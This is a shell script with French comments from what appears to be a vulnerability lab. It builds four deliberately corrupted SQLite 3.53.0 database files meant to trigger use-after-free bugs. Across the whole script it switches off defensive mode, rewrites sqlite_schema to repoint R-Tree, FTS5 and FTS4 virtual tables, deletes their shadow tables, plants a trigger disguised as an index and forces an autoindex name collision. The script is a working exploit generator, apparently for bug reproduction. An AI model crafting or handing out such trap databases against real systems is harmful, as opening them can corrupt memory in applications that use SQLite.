#!/bin/sh
# mkdbs.sh -- construit les bases piegees de uaf-reuse-lab avec SQLite 3.53.0.
# Usage : WORK=/tmp/uaf-reuse-lab sh mkdbs.sh   (les .db vont dans $WORK)
# NE JAMAIS lancer VACUUM sur o1*.db : le piege disparaitrait.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
W=${WORK:-/tmp/uaf-reuse-lab}
CLI=${CLI:-$W/sqlite3_353_cli}
mkdir -p "$W"
rm -f "$W/o1.db" "$W/ai.db" "$W/o1_fts5.db" "$W/o1_fts4.db"

# --- bug 28 (R-Tree/Btree UAF), recette OSS-Scanner bug 28 / duper-cves -----
"$CLI" "$W/o1.db" <<'SQL'
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
SQL

# --- e6289517ea (collision sqlite_autoindex_* -> UAF Index au chargement) ---
"$CLI" "$W/ai.db" <<'SQL'
.dbconfig defensive off
CREATE TABLE t0(x);
CREATE INDEX i0 ON t0(x);
CREATE TABLE comtax(c1 UNIQUE, c2 UNIQUE, c3 UNIQUE, c4 UNIQUE, c5 UNIQUE,
                    c6 UNIQUE, c7 UNIQUE, c8 UNIQUE, c9 UNIQUE, c10 UNIQUE);
PRAGMA writable_schema=ON;
UPDATE sqlite_schema SET name='sqlite_autoindex_comtax_10',
   sql='CREATE INDEX sqlite_autoindex_comtax_10 ON t0(x)' WHERE name='i0';
PRAGMA writable_schema=RESET;
SQL

# --- variante bug 28 : un vtab FTS5 en transaction AVANT le R-Tree ----------
# Le trigger ecrit d'abord dans f (fts5, cree dans vacuum_db) puis dans r.
"$CLI" "$W/o1_fts5.db" <<'SQL'
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE f USING fts5(x);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
UPDATE sqlite_schema SET rootpage=3 WHERE name='f';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*' OR name GLOB 'f_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO f VALUES(''hello''); INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
SQL

# --- variante bug 28 : un vtab FTS4 (fts3) en transaction AVANT le R-Tree ---
"$CLI" "$W/o1_fts4.db" <<'SQL'
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE f USING fts4(x);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
UPDATE sqlite_schema SET rootpage=3 WHERE name='f';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*' OR name GLOB 'f_*'
   OR tbl_name GLOB 'r_*' OR tbl_name GLOB 'f_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO f VALUES(''hello''); INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
SQL

ls -l "$W"/*.db
